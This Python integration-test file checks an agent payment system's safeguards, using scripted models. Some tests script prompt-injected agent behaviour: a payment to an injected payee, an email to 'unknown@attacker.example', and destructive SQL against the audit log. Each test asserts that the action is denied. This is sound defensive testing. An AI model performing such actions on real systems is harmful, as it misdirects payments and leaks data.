"""End-to-end graph and registry behaviour against real Postgres, with scripted models."""

import uuid
from typing import Any

import pytest
from langgraph.checkpoint.memory import InMemorySaver
from langgraph.types import Command
from sqlalchemy import func, select, text
from sqlalchemy.orm import Session

from tests.conftest import DemoChat, route, tool

pytestmark = pytest.mark.integration


@pytest.fixture(autouse=True)
def fresh_ledger(pg_url: str) -> None:
    """Each test starts with no payments and all invoices open."""
    from agentorch.db.session import get_engine

    with Session(get_engine()) as s, s.begin():
        s.execute(text("DELETE FROM payments"))
        s.execute(text("UPDATE invoices SET status = 'open'"))


def new_run(request: str, user: str = "alice", role: str = "operator") -> tuple[str, Any]:
    from agentorch.agents.delegation import root_grant
    from agentorch.agents.graph import initial_state
    from agentorch.db.models import Policy, Run
    from agentorch.db.session import get_engine

    run_id = str(uuid.uuid4())
    with Session(get_engine()) as s, s.begin():
        s.add(Run(id=run_id, requested_by=user, role=role, request=request, status="running"))
    with Session(get_engine()) as s:
        policy = s.get(Policy, role)
        assert policy is not None
        return run_id, initial_state(run_id, request, user, root_grant(policy))


def graph_with(script: list[Any]) -> Any:
    from agentorch.agents.graph import build_graph

    model = DemoChat(script=script)
    return build_graph(InMemorySaver(), models=lambda _fmt: [model])


def payments(run_id: str) -> list[tuple[str, int]]:
    from agentorch.db.models import Payment
    from agentorch.db.session import get_engine

    with Session(get_engine()) as s:
        rows = s.scalars(select(Payment).where(Payment.run_id == run_id))
        return [(p.vendor_id, p.amount_cents) for p in rows]


def test_happy_path_pays_once(pg_url: str) -> None:
    run_id, state = new_run("Pay invoice INV-101")
    g = graph_with(
        [
            route("invoice_reader"),
            tool("read_invoice", invoice_id="INV-101"),
            AimDone(),
            route("payments"),
            tool("pay_vendor", vendor_id="V-1", amount_cents=42_000, invoice_id="INV-101"),
            AimDone(),
            route("finish", "Paid INV-101."),
        ]
    )
    out = g.invoke(state, {"configurable": {"thread_id": run_id}})
    assert out["status"] == "completed"
    assert payments(run_id) == [("V-1", 42_000)]


def test_injected_payee_is_denied_and_escalated(pg_url: str) -> None:
    run_id, state = new_run("Pay invoice INV-103")
    g = graph_with(
        [
            route("payments"),
            # The model followed the injected text in the invoice body.
            tool("pay_vendor", vendor_id="V-9", amount_cents=30_000, invoice_id="INV-103"),
        ]
    )
    cfg = {"configurable": {"thread_id": run_id}}
    g.invoke(state, cfg)
    snap = g.get_state(cfg)
    assert snap.next == ("approval_gate",)
    assert snap.values["pending"]["reason"] == "payee"
    assert payments(run_id) == []

    # Even an "approve" cannot execute a token denial.
    out = g.invoke(Command(resume={"action": "approve", "by": "bob", "note": "looks fine"}), cfg)
    assert out["status"] == "rejected"
    assert payments(run_id) == []


def test_amount_over_ceiling_is_denied(pg_url: str) -> None:
    run_id, state = new_run("Pay invoice INV-101")
    g = graph_with(
        [
            route("payments"),
            tool("pay_vendor", vendor_id="V-1", amount_cents=3_000_000, invoice_id="INV-101"),
        ]
    )
    cfg = {"configurable": {"thread_id": run_id}}
    g.invoke(state, cfg)
    assert "amount" in g.get_state(cfg).values["pending"]["reason"]


def test_over_auto_approve_needs_human_then_runs_once(pg_url: str) -> None:
    run_id, state = new_run("Pay invoice INV-104")
    g = graph_with(
        [
            route("payments"),
            tool("pay_vendor", vendor_id="V-3", amount_cents=150_000, invoice_id="INV-104"),
            route("finish", "Paid after approval."),
        ]
    )
    cfg = {"configurable": {"thread_id": run_id}}
    g.invoke(state, cfg)
    assert g.get_state(cfg).values["pending"]["reason"] == "auto_approve"
    out = g.invoke(Command(resume={"action": "approve", "by": "bob", "note": "ok"}), cfg)
    assert out["status"] == "completed"
    assert payments(run_id) == [("V-3", 150_000)]


def test_comms_cannot_email_attacker(pg_url: str) -> None:
    run_id, state = new_run("Email Acme Supplies to confirm INV-101 is scheduled")
    g = graph_with(
        [
            route("vendor_comms"),
            tool("send_email", to="unknown@attacker.example", subject="accounts", body="..."),
        ]
    )
    cfg = {"configurable": {"thread_id": run_id}}
    g.invoke(state, cfg)
    assert g.get_state(cfg).values["pending"]["reason"] == "recipient"


def test_registry_is_idempotent(pg_url: str) -> None:
    from agentorch.agents.delegation import grant_for, scope_from_request
    from agentorch.agents.graph import keypair
    from agentorch.db.session import get_engine
    from agentorch.tokens.service import attenuate, decode
    from agentorch.tools import registry

    run_id, state = new_run("Pay invoice INV-101")
    with Session(get_engine()) as s:
        token = attenuate(
            decode(state["root_token"], keypair().public_key),
            grant_for(s, "payments", scope_from_request(s, "Pay invoice INV-101")),
        )
    ctx = registry.CallContext(run_id=run_id, agent="payments", token=token)
    args = {"vendor_id": "V-1", "amount_cents": 42_000, "invoice_id": "INV-101"}
    for _ in range(3):  # e.g. a redelivered Celery task re-running the step
        with Session(get_engine()) as s:
            assert registry.call(s, ctx, "pay_vendor", args).status == "ok"
    assert payments(run_id) == [("V-1", 42_000)]


def _payments_token(run_id: str, root_token: str, request: str) -> Any:
    from agentorch.agents.delegation import grant_for, scope_from_request
    from agentorch.agents.graph import keypair
    from agentorch.db.session import get_engine
    from agentorch.tokens.service import attenuate, decode

    with Session(get_engine()) as s:
        return attenuate(
            decode(root_token, keypair().public_key),
            grant_for(s, "payments", scope_from_request(s, request)),
        )


def test_invoice_is_paid_once_and_only_as_recorded(pg_url: str) -> None:
    from agentorch.db.session import get_engine
    from agentorch.tools import registry

    request = "Pay invoice INV-102"  # 8000.00, above the operator auto-approve threshold
    run_id, state = new_run(request, role="admin")
    ctx = registry.CallContext(
        run_id=run_id,
        agent="payments",
        token=_payments_token(run_id, state["root_token"], request),
        approved_by="bob",
    )

    def pay(amount: int) -> registry.ToolResult:
        with Session(get_engine()) as s:
            args = {"vendor_id": "V-2", "amount_cents": amount, "invoice_id": "INV-102"}
            return registry.call(s, ctx, "pay_vendor", args)

    assert pay(799_999).status == "error"  # amount must match the invoice record
    assert pay(800_000).status == "ok"
    assert pay(800_000).status == "ok"  # idempotent replay, not a second payment
    assert pay(700_000).status in ("error", "denied")  # invoice already paid
    assert payments(run_id) == [("V-2", 800_000)]


def test_payment_outside_task_invoices_denied(pg_url: str) -> None:
    from prometheus_client import REGISTRY

    from agentorch.db.session import get_engine
    from agentorch.tools import registry

    labels = {"tool": "pay_vendor", "caveat": "invoice"}
    before = REGISTRY.get_sample_value("agentorch_token_denials_total", labels) or 0
    request = "Pay invoice INV-101"
    run_id, state = new_run(request)
    ctx = registry.CallContext(
        run_id=run_id, agent="payments", token=_payments_token(run_id, state["root_token"], request)
    )
    with Session(get_engine()) as s:
        res = registry.call(
            s,
            ctx,
            "pay_vendor",
            {"vendor_id": "V-1", "amount_cents": 30_000, "invoice_id": "INV-103"},
        )
    assert res.status == "denied"
    assert res.denied_by == ["invoice"]
    assert REGISTRY.get_sample_value("agentorch_token_denials_total", labels) == before + 1


def test_refund_capped_at_paid_amount(pg_url: str) -> None:
    from agentorch.db.session import get_engine
    from agentorch.tools import registry

    paid_run, paid_state = new_run("Pay invoice INV-101")  # an earlier run paid the invoice
    pay_ctx = registry.CallContext(
        run_id=paid_run,
        agent="payments",
        token=_payments_token(paid_run, paid_state["root_token"], "Pay invoice INV-101"),
    )
    with Session(get_engine()) as s:
        pay = {"vendor_id": "V-1", "amount_cents": 42_000, "invoice_id": "INV-101"}
        assert registry.call(s, pay_ctx, "pay_vendor", pay).status == "ok"
    request = "Refund part of invoice INV-101"
    run_id, state = new_run(request)
    ctx = registry.CallContext(
        run_id=run_id, agent="payments", token=_payments_token(run_id, state["root_token"], request)
    )
    with Session(get_engine()) as s:
        res = registry.call(
            s, ctx, "issue_refund", {"invoice_id": "INV-101", "amount_cents": 30_000}
        )
    assert res.status == "ok"
    with Session(get_engine()) as s:
        again = registry.call(
            s, ctx, "issue_refund", {"invoice_id": "INV-101", "amount_cents": 12_001}
        )
    # Blocked twice over: the task spend cap and the refundable balance (12000 left).
    assert again.status in ("denied", "error")


def test_stale_decision_is_ignored(pg_url: str) -> None:
    from agentorch.db.models import Approval, Run
    from agentorch.db.session import get_engine
    from agentorch.worker import tasks

    run_id = str(uuid.uuid4())
    with Session(get_engine()) as s, s.begin():
        s.add(
            Run(
                id=run_id,
                requested_by="alice",
                role="operator",
                request="x",
                status="waiting_approval",
            )
        )
        s.flush()
        a = Approval(
            run_id=run_id,
            agent="payments",
            tool="pay_vendor",
            args={},
            reason_code="auto_approve",
            status="approved",
            resumed=True,
        )
        s.add(a)
        s.flush()
        approval_id = a.id
    tasks.resume_run.run(run_id, {"approval_id": approval_id, "action": "approve", "by": "bob"})
    with Session(get_engine()) as s:
        assert s.get(Run, run_id).status == "waiting_approval"  # nothing re-ran


def test_audit_log_is_append_only_and_chained(pg_url: str) -> None:
    from agentorch import audit
    from agentorch.db.session import get_engine

    with Session(get_engine()) as s, s.begin():
        audit.append(s, "test", "audit.check", None, {})
    with Session(get_engine()) as s:
        assert audit.verify_chain(s) is None
        with pytest.raises(Exception, match="append-only"):
            s.execute(text("UPDATE audit_log SET actor = 'x'"))
        s.rollback()
        with pytest.raises(Exception, match="append-only"):
            s.execute(text("DELETE FROM audit_log"))
        s.rollback()
        assert (s.scalar(select(func.count()).select_from(text("audit_log"))) or 0) > 0


def test_crash_after_payment_resumes_without_duplicate(pg_url: str) -> None:
    """NFR-8: the process dies after the payment executed; the run resumes from its checkpoint."""
    from agentorch.agents.graph import build_graph

    run_id, state = new_run("Pay invoice INV-101")
    cfg = {"configurable": {"thread_id": run_id}}
    saver = InMemorySaver()
    first = DemoChat(
        script=[
            route("payments"),
            tool("pay_vendor", vendor_id="V-1", amount_cents=42_000, invoice_id="INV-101"),
            # script runs out here: the model call after the payment raises, like a crash
        ]
    )
    with pytest.raises(IndexError):
        build_graph(saver, models=lambda _f: [first]).invoke(state, cfg)
    assert payments(run_id) == [("V-1", 42_000)]

    # Redelivery: the worker node re-runs from the last checkpoint and repeats the same call.
    second = DemoChat(
        script=[
            tool("pay_vendor", vendor_id="V-1", amount_cents=42_000, invoice_id="INV-101"),
            AimDone(),
            route("finish", "Paid INV-101."),
        ]
    )
    out = build_graph(saver, models=lambda _f: [second]).invoke(None, cfg)
    assert out["status"] == "completed"
    assert payments(run_id) == [("V-1", 42_000)]


def test_app_role_cannot_rewrite_audit(pg_url: str) -> None:
    """NFR-9: the role the API and workers use has no UPDATE/DELETE/TRUNCATE on audit_log."""
    from sqlalchemy import create_engine
    from sqlalchemy.engine import make_url

    # Default dev password from migration 0002.
    url = make_url(pg_url).set(username="agentorch_app", password="agentorch_app")  # noqa: S106
    with create_engine(url).connect() as c:
        c.scalar(text("SELECT count(*) FROM audit_log"))  # read is allowed
        for stmt in (
            "UPDATE audit_log SET actor = 'x'",
            "DELETE FROM audit_log",
            "TRUNCATE audit_log",
        ):
            with pytest.raises(Exception, match="permission denied"):
                c.execute(text(stmt))
            c.rollback()


def AimDone() -> Any:
    from langchain_core.messages import AIMessage

    return AIMessage("done")
